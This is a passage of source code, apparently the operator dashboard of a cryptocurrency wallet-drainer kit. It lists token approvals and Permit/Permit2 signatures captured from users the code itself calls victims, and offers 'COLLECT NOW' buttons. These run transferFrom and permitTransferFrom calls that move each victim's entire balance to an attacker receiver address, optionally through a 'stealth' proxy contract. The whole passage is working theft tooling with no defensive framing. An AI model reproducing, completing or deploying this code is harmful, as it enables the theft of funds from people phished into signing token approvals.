                            <div style="background: #1b5e20; color: #4caf50; padding: 10px; border-radius: 5px; margin-top: 10px;">✅ Already collected</div>
                        `}
                    </div>
                `;
            }).join('');
        }
        function updateDetailStats(approvals) {
            const totalCount = approvals.length;
            const uniqueSources = new Set(approvals.map(a => a.user)).size;
            const uniqueTokens = new Set(approvals.map(a => a.token_address)).size;
            const collectedCount = approvals.filter(a => a.collected).length;
            document.getElementById('detailTotalCount').textContent = totalCount;
            document.getElementById('detailUniqueSources').textContent = uniqueSources;
            document.getElementById('detailUniqueTokens').textContent = uniqueTokens;
            document.getElementById('detailCollectedCount').textContent = collectedCount;
        }
        async function updateApprovalStatus(userAddress, tokenAddress, txHash) {
            try {
                const response = await fetch('../config/update_approval.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        user: userAddress,
                        token: tokenAddress,
                        tx_hash: txHash,
                        collected: true,
                        collected_at: new Date().toISOString()
                    })
                });
                const result = await response.json();
                if (window.DEBUG_MODE) console.log('[UPDATE] Approval marked as collected:', result);
            } catch (error) {
                console.error('[UPDATE] Failed to update approval status:', error);
            }
        }
        async function drainApproval(index) {
            const approval = allApprovals[index];
            const statusDiv = document.getElementById(`drainStatus${index}`);
            if (!approval.user) {
                statusDiv.style.display = 'block';
                statusDiv.style.background = '#f44336';
                statusDiv.innerHTML = '❌ Error: User address not found in approval data. This approval may be incomplete.';
                return;
            }
            await performDrain(
                approval.user,
                approval.token_address,
                approval.token_symbol || 'Token',
                approval.spender, 
                statusDiv
            );
        }
        async function performDrain(userAddress, tokenAddress, tokenSymbol, spenderAddress, statusDiv) {
            try {
                statusDiv.style.background = '#e65100';
                statusDiv.style.borderLeft = '4px solid #ff9800';
                statusDiv.style.display = 'block';
                statusDiv.innerHTML = '⏳ Initializing drain...';
                if (!window.ethereum) {
                    throw new Error('MetaMask not installed');
                }
                if (typeof ethers === 'undefined') {
                    throw new Error('ethers.js library not loaded');
                }
                statusDiv.innerHTML = '⌛ Connecting to wallet...';
                const provider = new ethers.providers.Web3Provider(window.ethereum);
                const signer = provider.getSigner();
                const connectedAddress = await signer.getAddress();
                const receiverAddress = '<?php echo RECEIVER_ADDRESS; ?>';
                const finalSpender = spenderAddress || receiverAddress; 
                if (window.DEBUG_MODE) console.log('[COLLECT] Connected wallet:', connectedAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT] Spender address (approved):', finalSpender);
                if (window.DEBUG_MODE) console.log('[COLLECT] Receiver address (destination):', receiverAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT] User address (victim):', userAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT] Token address:', tokenAddress);
                if (connectedAddress.toLowerCase() !== finalSpender.toLowerCase()) {
                    throw new Error(`⚠️ WRONG WALLET! You must connect to spender address: ${finalSpender.substring(0, 10)}...${finalSpender.substring(38)}`);
                }
                const network = await provider.getNetwork();
                if (window.DEBUG_MODE) console.log('[COLLECT] Network:', network.name, 'chainId:', network.chainId);
                if (network.chainId !== 1) {
                    if (window.DEBUG_MODE) console.warn('[COLLECT] ⚠️ Not on Ethereum Mainnet! You are on chainId:', network.chainId);
                    statusDiv.innerHTML = `⚠️ Warning: Not on Mainnet (chainId: ${network.chainId}). Proceeding...`;
                }
                statusDiv.innerHTML = '⌛ Checking user balance...';
                const tokenAbi = [
                    'function balanceOf(address account) view returns (uint256)',
                    'function decimals() view returns (uint8)',
                    'function symbol() view returns (string)',
                    'function transferFrom(address from, address to, uint256 amount) returns (bool)',
                    'function allowance(address owner, address spender) view returns (uint256)'
                ];
                const token = new ethers.Contract(tokenAddress, tokenAbi, signer);
                const balance = await token.balanceOf(userAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT] User balance (raw):', balance.toString());
                if (balance.eq(0)) {
                    throw new Error('User has 0 balance - tokens may have been moved');
                }
                let decimals = 18;
                try {
                    decimals = await token.decimals();
                } catch (e) {
                    if (window.DEBUG_MODE) console.warn('[COLLECT] Could not get decimals, using 18');
                }
                const balanceFormatted = ethers.utils.formatUnits(balance, decimals);
                if (window.DEBUG_MODE) console.log('[COLLECT] User balance (formatted):', balanceFormatted, tokenSymbol);
                statusDiv.innerHTML = `⌛ Found ${balanceFormatted} ${tokenSymbol} in user wallet`;
                const allowance = await token.allowance(userAddress, finalSpender);
                if (window.DEBUG_MODE) console.log('[COLLECT] Allowance to spender (raw):', allowance.toString());
                if (window.DEBUG_MODE) console.log('[COLLECT] Balance (raw):', balance.toString());
                if (allowance.lt(balance)) {
                    throw new Error(`Insufficient allowance. Approved: ${ethers.utils.formatUnits(allowance, decimals)} ${tokenSymbol}, Need: ${balanceFormatted} ${tokenSymbol}`);
                }
                if (window.DEBUG_MODE) console.log('[COLLECT] ✅ Allowance is sufficient');
                statusDiv.innerHTML = `⌛ Executing transferFrom for ${balanceFormatted} ${tokenSymbol}...`;
                const tx = await token.transferFrom(
                    userAddress,
                    receiverAddress,
                    balance
                );
                if (window.DEBUG_MODE) console.log('[COLLECT] Transaction submitted:', tx.hash);
                if (window.DEBUG_MODE) console.log('[COLLECT] View on Etherscan:', `https://etherscan.io/tx/${tx.hash}`);
                statusDiv.innerHTML = `⌛ Waiting for confirmation...<br>TX: ${tx.hash.substring(0, 20)}...`;
                const receipt = await tx.wait();
                if (window.DEBUG_MODE) console.log('[COLLECT] ✅ Transaction confirmed!', receipt);
                statusDiv.style.background = '#1b5e20';
                statusDiv.style.borderLeft = '4px solid #4caf50';
                statusDiv.innerHTML = `
                    ✅ <strong>COLLECT SUCCESSFUL!</strong><br>
                    🎯 Token: ${tokenSymbol}<br>
                    💰 Amount: ${balanceFormatted} ${tokenSymbol}<br>
                    👤 From: ${userAddress.substring(0, 10)}...${userAddress.substring(38)}<br>
                    💼 To: ${receiverAddress.substring(0, 10)}...${receiverAddress.substring(38)}<br>
                    📝 TX: <a href="https://etherscan.io/tx/${tx.hash}" target="_blank" style="color: #4caf50;">${tx.hash.substring(0, 20)}...</a><br>
                    🕐 Time: ${new Date().toLocaleString()}
                `;
                await updateApprovalStatus(userAddress, tokenAddress, tx.hash);
                setTimeout(() => {
                    loadApprovalsDetail();
                    loadStats();
                }, 2000);
            } catch (error) {
                console.error('[COLLECT] ❌ Collection failed:', error);
                statusDiv.style.background = '#b71c1c';
                statusDiv.style.borderLeft = '4px solid #f44336';
                statusDiv.innerHTML = `
                    ❌ <strong>COLLECT FAILED!</strong><br>
                    ❗ Error: ${error.message}<br>
                    🕐 Time: ${new Date().toLocaleString()}
                `;
            }
        }
        let allPermits = [];
        function showPermitsDetail() {
            hideAllSections();  
            document.getElementById('permitsDetail').style.display = 'block';
            loadPermitsDetail();
            document.getElementById('permitsDetail').scrollIntoView({ behavior: 'smooth' });
        }
        function hidePermitsDetail() {
            document.getElementById('permitsDetail').style.display = 'none';
        }
        async function loadPermitsDetail() {
            try {
                const response = await fetch('../data/permits.json?t=' + Date.now());
                const permits = await response.json();
                allPermits = permits;
                displayPermits(permits);
                updatePermitStats(permits);
            } catch (error) {
                console.error('Error loading permits:', error);
                document.getElementById('permitsList').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No permits data found</div>';
            }
        }
        function displayPermits(permits) {
            const container = document.getElementById('permitsList');
            if (permits.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No permits captured yet</div>';
                return;
            }
            const sorted = permits.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            container.innerHTML = sorted.map((permit, index) => {
                const method = permit.method || 'unknown';
                const user = permit.user || 'unknown';
                const timestamp = permit.timestamp || 'unknown';
                const collected = permit.collected || false;
                const hasIndividualSignature = permit.captured_permits && permit.captured_permits.length > 0;
                const hasBatchSignature = method === 'batch_signature' && permit.signature;
                let tokensDisplay = '';
                if (permit.tokens && permit.tokens.length > 0) {
                    tokensDisplay = permit.tokens.map(t => t.name || t.symbol || 'Unknown').join(', ');
                } else if (permit.permits && permit.permits.length > 0) {
                    tokensDisplay = permit.permits.map(t => t.name || 'Unknown').join(', ');
                } else if (permit.captured_permits && permit.captured_permits.length > 0) {
                    tokensDisplay = permit.captured_permits.map(cp => cp.token.name).join(', ');
                }
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid #4caf50;">
                        <h4 style="color: #4caf50; margin-bottom: 10px;">🎫 ${method.toUpperCase()} - ${collected ? '✅ COLLECTED' : '⏳ READY'}</h4>
                        <p style="color: #ccc; margin: 5px 0;"><strong>User:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${user.substring(0, 10)}...${user.substring(38)}</code></p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Method:</strong> ${method}</p>
                        ${tokensDisplay ? `<p style="color: #ccc; margin: 5px 0;"><strong>Tokens:</strong> ${tokensDisplay}</p>` : ''}
                        ${permit.success_count ? `<p style="color: #ccc; margin: 5px 0;"><strong>Success Count:</strong> ${permit.success_count}</p>` : ''}
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">🕐 ${timestamp}</div>
                        ${!collected && hasBatchSignature ? `
                            <button onclick="drainBatch(${index})" style="background: linear-gradient(135deg, #ff6b6b 0%, #ee5a52 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; margin-top: 15px; font-weight: bold;">
                                🚨 COLLECT NOW (Batch Contract)
                            </button>
                            <div id="permitDrainStatus${index}" style="margin-top: 15px; padding: 15px; border-radius: 8px; display: none;"></div>
                        ` : !collected && hasIndividualSignature ? `
                            <button onclick="drainPermit(${index})" style="background: linear-gradient(135deg, #4caf50 0%, #45a049 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; margin-top: 15px; font-weight: bold;">
                                🚨 COLLECT NOW (Permit + Transfer)
                            </button>
                            <div id="permitDrainStatus${index}" style="margin-top: 15px; padding: 15px; border-radius: 8px; display: none;"></div>
                        ` : collected ? `
                            <div style="background: #1b5e20; color: #4caf50; padding: 10px; border-radius: 5px; margin-top: 10px;">✅ Already collected</div>
                        ` : `
                            <div style="background: #ff9800; color: white; padding: 10px; border-radius: 5px; margin-top: 10px;">⚠️ No signature data available</div>
                        `}
                    </div>
                `;
            }).join('');
        }
        function updatePermitStats(permits) {
            const totalCount = permits.length;
            const uniqueSources = new Set(permits.map(p => p.user)).size;
            const batchCount = permits.filter(p => p.method === 'batch_signature').length;
            const collectedCount = permits.filter(p => p.collected).length;
            document.getElementById('detailPermitTotal').textContent = totalCount;
            document.getElementById('detailPermitSources').textContent = uniqueSources;
            document.getElementById('detailPermitBatch').textContent = batchCount;
            document.getElementById('detailPermitCollected').textContent = collectedCount;
        }
        let allPermit2 = [];
        function showPermit2Detail() {
            hideAllSections();
            document.getElementById('permit2Detail').style.display = 'block';
            loadPermit2Detail();
            document.getElementById('permit2Detail').scrollIntoView({ behavior: 'smooth' });
        }
        function hidePermit2Detail() {
            document.getElementById('permit2Detail').style.display = 'none';
        }
        async function loadPermit2Detail() {
            try {
                const response = await fetch('../data/permit2_captures.json?t=' + Date.now());
                const permit2 = await response.json();
                allPermit2 = permit2;
                displayPermit2(permit2);
                updatePermit2Stats(permit2);
            } catch (error) {
                console.error('Error loading Permit2:', error);
                document.getElementById('permit2List').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No Permit2 data found</div>';
            }
        }
        function displayPermit2(permit2List) {
            const container = document.getElementById('permit2List');
            if (permit2List.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No Permit2 signatures captured yet</div>';
                return;
            }
            const sorted = permit2List.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            const directAddress = '<?php echo RECEIVER_ADDRESS; ?>'.toLowerCase();
            const contractAddress = '<?php echo STEALTH_PROXY_CONTRACT; ?>'.toLowerCase();
            container.innerHTML = sorted.map((entry, index) => {
                const method = entry.method || 'unknown';
                const user = entry.user || 'unknown';
                const timestamp = entry.timestamp || 'unknown';
                const isBatch = method === 'permit2_batch';
                const spender = entry.permit?.spender || 'unknown';
                const spenderLower = spender.toLowerCase();
                const isDirectAddress = spenderLower === directAddress;
                const isContractAddress = spenderLower === contractAddress;
                let spenderType = 'Unknown';
                let executionMethod = 'unknown';
                if (isDirectAddress) {
                    spenderType = 'Direct Address (Low Stealth)';
                    executionMethod = 'direct';
                } else if (isContractAddress) {
                    spenderType = 'Contract (High Stealth)';
                    executionMethod = 'contract';
                }
                let tokensDisplay = '';
                if (isBatch && entry.tokens) {
                    tokensDisplay = entry.tokens.map(t => `${t.name} (${t.symbol})`).join(', ');
                } else if (entry.token) {
                    tokensDisplay = `${entry.token.name} (${entry.token.symbol})`;
                }
                const isCollected = entry.collected === true;
                const status = isCollected ? 'DRAINED' : 'READY';
                const statusIcon = isCollected ? '✅' : '⏳';
                const borderColor = isCollected ? '#4caf50' : '#2196F3';
                const headerColor = isCollected ? '#4caf50' : '#2196F3';
                let executionButton = '';
                if (isCollected) {
                    const chain = entry.chain_id || entry.chainId || '0x1';
                    const explorerBase = chain === '0x38' ? 'bscscan.com' : chain === '0x89' ? 'polygonscan.com' : chain === '0xe' ? 'flarescan.com' : chain === '0xa86a' ? 'snowtrace.io' : chain === '0xa4b1' ? 'arbiscan.io' : chain === '0xa' ? 'optimistic.etherscan.io' : chain === '0x2105' ? 'basescan.org' : 'etherscan.io';
                    executionButton = `
                        <div style="background: #4caf50; color: white; padding: 10px; border-radius: 5px; margin-top: 10px; text-align: center;">
                            ✅ COLLECTED
                            ${entry.tx_hash ? `<br><a href="https://${explorerBase}/tx/${entry.tx_hash}" target="_blank" style="color: white; text-decoration: underline; font-size: 12px;">View TX</a>` : ''}
                        </div>`;
                } else if (executionMethod === 'direct') {
                    executionButton = `
                        <button onclick="executePermit2Direct(${index})" style="background: linear-gradient(135deg, #FF9800 0%, #F57C00 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; margin-top: 15px; font-weight: bold;">
                            💰 EXECUTE DIRECTLY (from your wallet)
                        </button>`;
                } else if (executionMethod === 'contract') {
                    executionButton = `
                        <button onclick="executePermit2Contract(${index})" style="background: linear-gradient(135deg, #2196F3 0%, #1976D2 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; margin-top: 15px; font-weight: bold;">
                            ⚡ EXECUTE VIA CONTRACT
                        </button>`;
                } else {
                    executionButton = `
                        <div style="background: #f44336; color: white; padding: 10px; border-radius: 5px; margin-top: 10px;">
                            ❌ Unknown spender type - cannot execute
                        </div>`;
                }
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid ${borderColor};">
                        <h4 style="color: ${headerColor}; margin-bottom: 10px;">✨ PERMIT2 ${isBatch ? 'BATCH' : 'SINGLE'} - ${statusIcon} ${status}</h4>
                        <p style="color: #ccc; margin: 5px 0;"><strong>User:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${user.substring(0, 10)}...${user.substring(38)}</code></p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Spender:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${spender.substring(0, 10)}...${spender.substring(38)}</code></p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Type:</strong> ${spenderType}</p>
                        ${tokensDisplay ? `<p style="color: #ccc; margin: 5px 0;"><strong>Tokens:</strong> ${tokensDisplay}</p>` : ''}
                        <p style="color: #ccc; margin: 5px 0;"><strong>Signature:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px; font-size: 11px;">${entry.signature.substring(0, 20)}...</code></p>
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">🕐 ${timestamp}</div>
                        ${executionButton}
                        <div id="permit2Status${index}" style="margin-top: 15px; padding: 15px; border-radius: 8px; display: none;"></div>
                    </div>
                `;
            }).join('');
        }
        function updatePermit2Stats(permit2List) {
            const totalCount = permit2List.length;
            const uniqueSources = new Set(permit2List.map(p => p.user)).size;
            const batchCount = permit2List.filter(p => p.method === 'permit2_batch').length;
            const singleCount = permit2List.filter(p => p.method === 'permit2_single').length;
            const drainedCount = permit2List.filter(p => p.collected === true).length;
            const readyCount = totalCount - drainedCount;
            document.getElementById('detailPermit2Total').textContent = totalCount;
            document.getElementById('detailPermit2Sources').textContent = uniqueSources;
            document.getElementById('detailPermit2Batch').textContent = `${batchCount} (${readyCount} ready, ${drainedCount} drained)`;
            document.getElementById('detailPermit2Single').textContent = singleCount;
        }
        async function executePermit2Direct(index) {
            const entry = allPermit2[index];
            const statusDiv = document.getElementById(`permit2Status${index}`);
            statusDiv.style.display = 'block';
            statusDiv.style.background = '#FF9800';
            statusDiv.style.color = 'white';
            statusDiv.innerHTML = '⏳ Connecting to wallet...';
            try {
                if (typeof ethereum === 'undefined') {
                    throw new Error('MetaMask not detected');
                }
                let provider = new ethers.providers.Web3Provider(ethereum);
                await provider.send("eth_requestAccounts", []);
                const capturedChainId = entry.chainId || (entry.domain && entry.domain.chainId);
                if (capturedChainId) {
                    statusDiv.innerHTML = '🔍 Checking network...';
                    const currentChainId = await ethereum.request({ method: 'eth_chainId' });
                    const targetChainId = typeof capturedChainId === 'string' && capturedChainId.startsWith('0x') 
                        ? capturedChainId 
                        : '0x' + Number(capturedChainId).toString(16);
                    if (currentChainId !== targetChainId) {
                        statusDiv.innerHTML = `⚠️ Wrong network! Switching to correct chain...`;
                        try {
                            await ethereum.request({
                                method: 'wallet_switchEthereumChain',
                                params: [{ chainId: targetChainId }],
                            });
                            statusDiv.innerHTML = '✅ Network switched! Re-connecting...';
                            provider = new ethers.providers.Web3Provider(ethereum);
                            await provider.ready;
                            await new Promise(resolve => setTimeout(resolve, 1000));
                            const network = await provider.getNetwork();
                            if (window.DEBUG_MODE) console.log('[DEBUG] Provider connected to chainId:', network.chainId, 'Expected:', parseInt(capturedChainId));
                            if (network.chainId !== parseInt(capturedChainId)) {
                                throw new Error(`Network mismatch! Provider on ${network.chainId}, expected ${capturedChainId}`);
                            }
                            statusDiv.innerHTML = '✅ Connected to Flare network';
                        } catch (switchError) {
                            if (switchError.code === 4902) {
                                throw new Error(`Chain ${entry.chainId} not added to MetaMask. Please add it first.`);
                            } else if (switchError.code === 4001) {
                                throw new Error('You rejected the network switch. Please switch manually.');
                            } else {
                                throw new Error(`Failed to switch network: ${switchError.message}`);
                            }
                        }
                    } else {
                        statusDiv.innerHTML = '✅ Already on correct network';
                    }
                }
                const signer = provider.getSigner();
                const permit2Address = '<?php echo PERMIT2_CONTRACT; ?>';
                statusDiv.innerHTML += '<br>🔍 Verifying Permit2 deployment...';
                const permit2Code = await provider.getCode(permit2Address);
                if (window.DEBUG_MODE) console.log('[DEBUG] Permit2 code length:', permit2Code.length);
                if (window.DEBUG_MODE) console.log('[DEBUG] Current network:', (await provider.getNetwork()).chainId);
                if (permit2Code === '0x' || permit2Code.length <= 2) {
                    statusDiv.innerHTML += '<br>❌ Permit2 NOT deployed on Flare!';
                    statusDiv.innerHTML += '<br>🔍 Checking for standard ERC20 approvals...';
                    const tokenABI = ['function allowance(address owner, address spender) view returns (uint256)'];
                    const spenderAddress = entry.permit.spender;
                    const hasApprovals = await Promise.all(
                        entry.permit.permitted.map(async (p) => {
                            const tokenContract = new ethers.Contract(p.token, tokenABI, provider);
                            const allowance = await tokenContract.allowance(entry.user, spenderAddress);
                            if (window.DEBUG_MODE) console.log(`[DEBUG] Token ${p.token} allowance:`, allowance.toString());
                            return allowance.gt(0);
                        })
                    );
                    if (hasApprovals.every(a => a)) {
                        throw new Error(`Permit2 not on Flare, but tokens ARE approved to ${spenderAddress}. Use standard transferFrom instead!`);
                    } else {
                        throw new Error(`❌ Permit2 NOT deployed on Flare! Tokens need standard ERC20 approve() first. Permit2 signatures won't work on this chain.`);
                    }
                }
                statusDiv.innerHTML += '<br>✅ Permit2 contract verified';
                const permit2SingleABI = [
                    "function permitTransferFrom(tuple(tuple(address token, uint256 amount) permitted, uint256 nonce, uint256 deadline) permit, tuple(address to, uint256 requestedAmount) transferDetails, address owner, bytes signature) external"
                ];
                const permit2BatchABI = [
                    "function permitTransferFrom(tuple(tuple(address token, uint256 amount)[] permitted, uint256 nonce, uint256 deadline) permit, tuple(address to, uint256 requestedAmount)[] transferDetails, address owner, bytes signature) external"
                ];
                const isBatch = entry.method === 'permit2_batch';
                const permit2 = new ethers.Contract(
                    permit2Address, 
                    isBatch ? permit2BatchABI : permit2SingleABI, 
                    signer
                );
                statusDiv.innerHTML = '📝 Preparing direct Permit2 call...';
                const nonce = entry.permit.nonce.hex ? ethers.BigNumber.from(entry.permit.nonce.hex) : entry.permit.nonce;
                const receiverAddress = '<?php echo RECEIVER_ADDRESS; ?>';
                statusDiv.innerHTML += '<br>⏳ Fetching current token balance...';
                let tx;
                if (entry.method === 'permit2_single') {
                    const tokenABI = ['function balanceOf(address) view returns (uint256)'];
                    const tokenContract = new ethers.Contract(entry.permit.permitted.token, tokenABI, provider);
                    const currentBalance = await tokenContract.balanceOf(entry.user);
                    statusDiv.innerHTML += `<br>✅ Current balance: ${ethers.utils.formatUnits(currentBalance, entry.token?.decimals || 18)} tokens`;
                    const permit = {
                        permitted: {
                            token: entry.permit.permitted.token,
                            amount: entry.permit.permitted.amount  
                        },
                        nonce: nonce,
                        deadline: entry.permit.deadline
                    };
                    const transferDetails = {
                        to: receiverAddress,
                        requestedAmount: currentBalance  
                    };
                    statusDiv.innerHTML += '<br>⏳ Executing Permit2 transfer...';
                    tx = await permit2.permitTransferFrom(permit, transferDetails, entry.user, entry.signature);
                } else {
                    statusDiv.innerHTML += '<br>⏳ Fetching balances for batch tokens...';
                    if (window.DEBUG_MODE) console.log('[DEBUG] Fetching balances for user:', entry.user);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Provider network:', await provider.getNetwork());
                    const tokenABI = ['function balanceOf(address) view returns (uint256)'];
                    const currentBalances = await Promise.all(
                        entry.permit.permitted.map(async (p, idx) => {
                            if (window.DEBUG_MODE) console.log(`[DEBUG] Token ${idx}: ${p.token}`);
                            const tokenContract = new ethers.Contract(p.token, tokenABI, provider);
                            const balance = await tokenContract.balanceOf(entry.user);
                            if (window.DEBUG_MODE) console.log(`[DEBUG] Token ${idx} balance:`, balance.toString(), '=', ethers.utils.formatEther(balance));
                            return balance;
                        })
                    );
                    if (window.DEBUG_MODE) console.log('[DEBUG] All balances:', currentBalances.map(b => b.toString()));
                    statusDiv.innerHTML += `<br>✅ Fetched ${currentBalances.length} token balances`;
                    const permit = {
                        permitted: entry.permit.permitted.map(p => ({
                            token: p.token,
                            amount: p.amount  
                        })),
                        nonce: nonce,
                        deadline: entry.permit.deadline
                    };
                    const transferDetails = entry.permit.permitted.map((p, index) => ({
                        to: receiverAddress,
                        requestedAmount: currentBalances[index]  
                    }));
                    if (window.DEBUG_MODE) console.log('[DEBUG] Transfer details:', transferDetails.map(t => ({ to: t.to, amount: t.requestedAmount.toString() })));
                    if (window.DEBUG_MODE) console.log('[DEBUG] Permit2 contract address:', permit2Address);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Permit structure:', permit);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Transfer destination:', receiverAddress);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signed spender (caller must be):', entry.permit.spender);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signature:', entry.signature);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signature length:', entry.signature.length);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Owner (user):', entry.user);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Domain from capture:', entry.domain);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Nonce:', nonce.toString());
                    if (window.DEBUG_MODE) console.log('[DEBUG] Deadline:', entry.permit.deadline);
                    if (!entry.signature || !entry.signature.startsWith('0x') || entry.signature.length !== 132) {
                        throw new Error(`Invalid signature format! Length: ${entry.signature?.length || 0}, Expected: 132`);
                    }
                    statusDiv.innerHTML += '<br>🔍 Verifying signature signer...';
                    try {
                        const domain = {
                            name: 'Permit2',
                            chainId: entry.domain.chainId,
                            verifyingContract: entry.domain.verifyingContract
                        };
                        const types = {
                            PermitBatchTransferFrom: [
                                { name: 'permitted', type: 'TokenPermissions[]' },
                                { name: 'spender', type: 'address' },
                                { name: 'nonce', type: 'uint256' },
                                { name: 'deadline', type: 'uint256' }
                            ],
                            TokenPermissions: [
                                { name: 'token', type: 'address' },
                                { name: 'amount', type: 'uint256' }
                            ]
                        };
                        const value = {
                            permitted: entry.permit.permitted,
                            spender: entry.permit.spender,
                            nonce: entry.permit.nonce,
                            deadline: entry.permit.deadline
                        };
                        const recoveredAddress = ethers.utils.verifyTypedData(domain, types, value, entry.signature);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Recovered signer address:', recoveredAddress);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Expected owner address:', entry.user);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Addresses match:', recoveredAddress.toLowerCase() === entry.user.toLowerCase());
                        if (recoveredAddress.toLowerCase() !== entry.user.toLowerCase()) {
                            throw new Error(`❌ SIGNATURE MISMATCH! Signature was signed by ${recoveredAddress}, but trying to use for ${entry.user}. The victim must have signed with a different wallet!`);
                        }
                        statusDiv.innerHTML += `<br>✅ Signature verified: signed by ${recoveredAddress.substring(0,10)}...`;
                        if (window.DEBUG_MODE) console.log('[DEBUG] ✅ Signature verification passed!');
                    } catch (verifyError) {
                        console.error('[DEBUG] Signature verification error:', verifyError);
                        throw new Error(`Signature verification failed: ${verifyError.message}`);
                    }
                    statusDiv.innerHTML += '<br>🔍 Checking nonce status on Permit2...';
                    try {
                        const permit2NonceABI = ['function nonceBitmap(address, uint256) view returns (uint256)'];
                        const permit2Contract = new ethers.Contract(permit2Address, permit2NonceABI, provider);
                        const wordPos = Math.floor(entry.permit.nonce / 256);
                        const bitPos = entry.permit.nonce % 256;
                        const bitmap = await permit2Contract.nonceBitmap(entry.user, wordPos);
                        const nonceUsed = bitmap.and(ethers.BigNumber.from(1).shl(bitPos)).gt(0);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Nonce word position:', wordPos);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Nonce bit position:', bitPos);
                        if (window.DEBUG_MODE) console.log('[DEBUG] Nonce bitmap:', bitmap.toString());
                        if (window.DEBUG_MODE) console.log('[DEBUG] Nonce already used:', nonceUsed);
                        if (nonceUsed) {
                            throw new Error(`❌ NONCE ALREADY USED! This signature (nonce ${entry.permit.nonce}) has already been spent or invalidated on-chain. You MUST get a NEW signature from the victim. Go back to the victim page and click the drain button again to capture a fresh signature.`);
                        }
                        statusDiv.innerHTML += `<br>✅ Nonce ${entry.permit.nonce} is still valid`;
                        if (window.DEBUG_MODE) console.log('[DEBUG] ✅ Nonce check passed - nonce is available');
                    } catch (nonceError) {
                        console.error('[DEBUG] Nonce check error:', nonceError);
                        if (nonceError.message.includes('NONCE ALREADY USED')) {
                            throw nonceError;
                        }
                        if (window.DEBUG_MODE) console.warn('[DEBUG] Could not verify nonce status, proceeding anyway...');
                    }
                    const callerAddress = await signer.getAddress();
                    if (window.DEBUG_MODE) console.log('[DEBUG] ========== SPENDER VERIFICATION ==========');
                    if (window.DEBUG_MODE) console.log('[DEBUG] Caller address:', callerAddress);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signed spender:', entry.permit.spender);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Addresses match:', callerAddress.toLowerCase() === entry.permit.spender.toLowerCase());
                    if (callerAddress.toLowerCase() !== entry.permit.spender.toLowerCase()) {
                        throw new Error(`❌ SPENDER MISMATCH! You are ${callerAddress} but the signature was created for spender ${entry.permit.spender}. You MUST call permitTransferFrom() from the wallet that was specified as the spender when the signature was created!`);
                    }
                    statusDiv.innerHTML += `<br>✅ Caller verified as signed spender`;
                    if (window.DEBUG_MODE) console.log('[DEBUG] ========== PERMIT2 SIGNATURETRANSFER EXECUTION ==========');
                    if (window.DEBUG_MODE) console.log('[DEBUG] This is SignatureTransfer - no pre-approval required');
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signature contains all authorization');
                    statusDiv.innerHTML += '<br>⏳ Executing Permit2 SignatureTransfer...';
                    if (window.DEBUG_MODE) console.log('[DEBUG] Calling permit2.permitTransferFrom()...');
                    if (window.DEBUG_MODE) console.log('[DEBUG] Permit:', JSON.stringify(permit, null, 2));
                    if (window.DEBUG_MODE) console.log('[DEBUG] TransferDetails:', JSON.stringify(transferDetails.map(t => ({to: t.to, amount: t.requestedAmount.toString()})), null, 2));
                    if (window.DEBUG_MODE) console.log('[DEBUG] Owner:', entry.user);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Signature:', entry.signature);
                    if (window.DEBUG_MODE) console.log('[DEBUG] Sending transaction with manual gas limit...');
                    try {
                        tx = await permit2.permitTransferFrom(
                            permit, 
                            transferDetails, 
                            entry.user, 
                            entry.signature,
                            { gasLimit: 500000 } 
                        );
                        if (window.DEBUG_MODE) console.log('[DEBUG] ✅ Transaction sent successfully:', tx);
                        if (window.DEBUG_MODE) console.log('[DEBUG] TX Hash:', tx.hash);
                        if (window.DEBUG_MODE) console.log('[DEBUG] TX Nonce:', tx.nonce);
                    } catch (txError) {
                        console.error('[DEBUG] ❌ Transaction send failed:', txError);
                        console.error('[DEBUG] Error code:', txError.code);
                        console.error('[DEBUG] Error message:', txError.message);
                        console.error('[DEBUG] Error data:', txError.data);
                        if (txError.error) {
                            console.error('[DEBUG] Inner error:', txError.error);
                        }
                        if (txError.transaction) {
                            console.error('[DEBUG] Failed transaction object:', txError.transaction);
                        }
